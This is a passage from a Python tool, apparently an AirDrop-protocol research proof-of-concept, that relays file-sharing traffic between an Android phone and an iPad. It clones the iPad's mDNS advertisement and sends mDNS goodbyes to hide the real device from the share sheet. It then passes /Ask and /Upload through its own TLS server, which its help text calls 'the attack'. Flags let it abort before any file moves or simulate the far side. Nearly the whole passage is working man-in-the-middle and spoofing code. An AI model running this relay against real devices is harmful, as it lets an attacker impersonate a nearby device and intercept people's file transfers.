            log("legB", "/Ask failed: %r" % (e,))
            await up.close()
            self.sessions.pop(conn_key, None)
            await self.reply(w, 500, {}, b"")
            return
        robj = parse_plist(rb)
        log("ask <", "from iPad (%d): %s" % (code, describe(robj)))
        if code != 200:
            await up.close()
            self.sessions.pop(conn_key, None)
        if self.args.abort_before_upload:
            log("ABORT", "--abort-before-upload: both prompts have now been shown "
                         "with the expected names; returning 200 to the Pixel and "
                         "tearing down before any file moves.")
            await self.reply(w, code, forwardable(rh), rb)
            await up.close()
            self.sessions.pop(conn_key, None)
            return
        await self.reply(w, code, forwardable(rh), rb)

    # -- /Upload ------------------------------------------------------------
    async def do_upload(self, method, path, headers, r, w, conn_key) -> None:
        """Stream the file through to the far side on the /Ask connection.

        With no bound /Ask on this connection the upload is refused with 500,
        which is what the receiver's own rule would do. Under
        --abort-before-upload it is refused before any byte is forwarded.
        """
        up = self.sessions.get(conn_key)
        if up is None:
            log("legA", "/Upload with no bound /Ask session on this connection; "
                        "Mosey's own rule would also reject this")
            await Http.read_body(r, headers, limit=1 << 30)
            await self.reply(w, 500, {}, b"")
            return
        if self.args.abort_before_upload:
            await self.reply(w, 500, {}, b"")
            return
        try:
            code, rh, rb = await up.stream_request(method, path, forwardable(headers),
                                                   r, headers)
            log("up  <", "iPad returned %d" % code)
            await self.reply(w, code, forwardable(rh), rb)
        except Exception as e:
            log("legB", "/Upload failed: %r" % (e,))
            await self.reply(w, 500, {}, b"")
        finally:
            await up.close()
            self.sessions.pop(conn_key, None)

    # -- run ----------------------------------------------------------------
    async def serve(self) -> None:
        """Start the TLS server on leg A and serve until cancelled."""
        ctx = server_ctx(self.args.cert_cn)
        srv = await asyncio.start_server(self.handle, host=self.args.listen,
                                         port=self.args.listen_port, ssl=ctx,
                                         reuse_address=True)
        for s in srv.sockets:
            log("legA", "listening on %r" % (s.getsockname(),))
        async with srv:
            await srv.serve_forever()


# --------------------------------------------------------------------------
# 7. main
# --------------------------------------------------------------------------

def rand_instance() -> str:
    """Return a random 12-hex-digit service instance label, as Apple uses."""
    return binascii.hexlify(os.urandom(6)).decode()


def main() -> None:
    """Parse the arguments, resolve the leg-A address, and run both tasks."""
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    a = p.add_argument_group("leg A: facing the Pixel (we are the receiver)")
    a.add_argument("--leg-a-iface", default="awdl0a",
                   help="interface carrying the AWDL data path to the Pixel")
    a.add_argument("--listen", default="::", help="bind address for our HTTPS server")
    a.add_argument("--listen-port", type=int, default=APPLE_AIRDROP_PORT,
                   help="Apple always uses 8770; Mosey reads the SRV port anyway")
    a.add_argument("--adv-addr", default=None,
                   help="IPv6 link-local we advertise in AAAA (default: read from --leg-a-iface)")
    a.add_argument("--instance", default=None,
                   help="12-hex _airdrop._tcp instance name (default: random). "
                        "Set this to the iPad's real instance to clone it.")
    a.add_argument("--adv-host", default=None,
                   help="SRV target (default: a random UUID.local, as Apple does)")
    a.add_argument("--txt", action="append",
                   default=None, help="TXT key=value; default mimics Apple "
                                      "(flags=111611, _dc=2)")
    a.add_argument("--suppress-instance", action="append", default=[],
                   help="send mDNS goodbyes for this instance so the real iPad "
                        "drops out of the Pixel's share sheet and only our clone "
                        "remains. Repeatable.")
    a.add_argument("--no-mdns", action="store_true",
                   help="do not advertise anything over mDNS. Use it when "
                        "discovery is being driven some other way, for example "
                        "by an injected Service Response element, which is the "
                        "route with prior evidence on this link")
    a.add_argument("--cert-cn", default="AirDrop",
                   help="common name in the self-signed certificate presented "
                        "on leg A. Neither peer validates it, so this is "
                        "cosmetic and exists to make the certificate "
                        "recognisable in a capture")

    b = p.add_argument_group("leg B: facing the iPad (we are the sender)")
    b.add_argument("--ipad", default=None,
                   help="iPad AWDL link-local, e.g. fe80::5cc5:4dff:fe89:f211")
    b.add_argument("--ipad-port", type=int, default=APPLE_AIRDROP_PORT,
                   help="port to dial on the Apple device. Apple always serves "
                        "8770, so change this only to point leg B at a "
                        "listener of your own")
    b.add_argument("--leg-b-iface", default="awdl0b",
                   help="scope id for the iPad's link-local address")

    c = p.add_argument_group("experiment control")
    c.add_argument("--abort-before-upload", action="store_true",
                   help="the cut-down experiment: relay /Discover and /Ask so both "
                        "users see the expected name, then tear down before any "
                        "file bytes move.")
    c.add_argument("--rewrite-ask", action="append", default=[], metavar="K=V",
                   help="override a key in the /Ask we send to the iPad. Default "
                        "is pure pass-through, which is the attack; use this only "
                        "for control runs.")
    c.add_argument("--rewrite-discover", action="append", default=[], metavar="K=V",
                   help="override a key in the /Discover response we return to the Pixel")
    c.add_argument("--sim-upstream", action="store_true",
                   help="no iPad and no second radio: synthesise leg B so leg A "
                        "can be brought up and measured on its own")
    c.add_argument("--sim-name", default="Meeting Room iPad",
                   help="ReceiverComputerName the simulated far side reports "
                        "under --sim-upstream. This is the name that would "
                        "appear in the sender's share sheet, so set it to "
                        "something no real device is called")
    c.add_argument("--sim-model", default="iPad13,4",
                   help="ReceiverModelName the simulated far side reports "
                        "under --sim-upstream, which is what selects the glyph "
                        "beside the name")

    args = p.parse_args()
    if not args.sim_upstream and not args.ipad:
        p.error("--ipad is required unless --sim-upstream")

    if args.instance is None:
        args.instance = rand_instance()
    if args.adv_host is None:
        args.adv_host = str(uuid.uuid4()).lower()
    if args.txt is None:
        args.txt = ["flags=111611", "_dc=2"]

    addr = args.adv_addr
    if addr is None and not args.no_mdns:
        addr = link_local_of(args.leg_a_iface)
        if addr is None:
            p.error("could not read a link-local address from %s; pass --adv-addr "
                    "or --no-mdns" % args.leg_a_iface)

    relay = Relay(args)

    async def run():
        """Run the leg-A server and, unless --no-mdns, the responder beside it."""
        tasks = [asyncio.create_task(relay.serve())]
        if not args.no_mdns:
            m = MdnsResponder(args.leg_a_iface, addr, args.instance, args.adv_host,
                              args.listen_port, args.txt, args.suppress_instance)
            tasks.append(asyncio.create_task(m.run()))
        await asyncio.gather(*tasks)

    log("start", "leg A iface=%s addr=%s instance=%s host=%s.local port=%d"
        % (args.leg_a_iface, addr, args.instance, args.adv_host, args.listen_port))
    log("start", "leg B %s" % ("SIMULATED" if args.sim_upstream
                               else "[%s%%%s]:%d" % (args.ipad, args.leg_b_iface, args.ipad_port)))
    if args.abort_before_upload:
        log("start", "MODE: name relay only, aborting before /Upload")
    try:
        asyncio.run(run())
    except KeyboardInterrupt:
        log("stop", "names observed: Pixel saw %r, iPad saw %r"
            % (relay.saw_receiver_name, relay.saw_sender_name))


def link_local_of(iface: str) -> str | None:
    """Read the first link-local IPv6 address of one interface, or None.

    Reads /proc/net/if_inet6 directly rather than shelling out, so that the
    relay has no dependency on the ip binary.
    """
    try:
        with open("/proc/net/if_inet6") as f:
            for line in f:
                parts = line.split()
                if len(parts) >= 6 and parts[-1] == iface and parts[0].startswith("fe80"):
                    h = parts[0]
                    return str(ipaddress.IPv6Address(
                        ":".join(h[i:i + 4] for i in range(0, 32, 4))))
    except OSError:
        pass
    return None


if __name__ == "__main__":
    main()
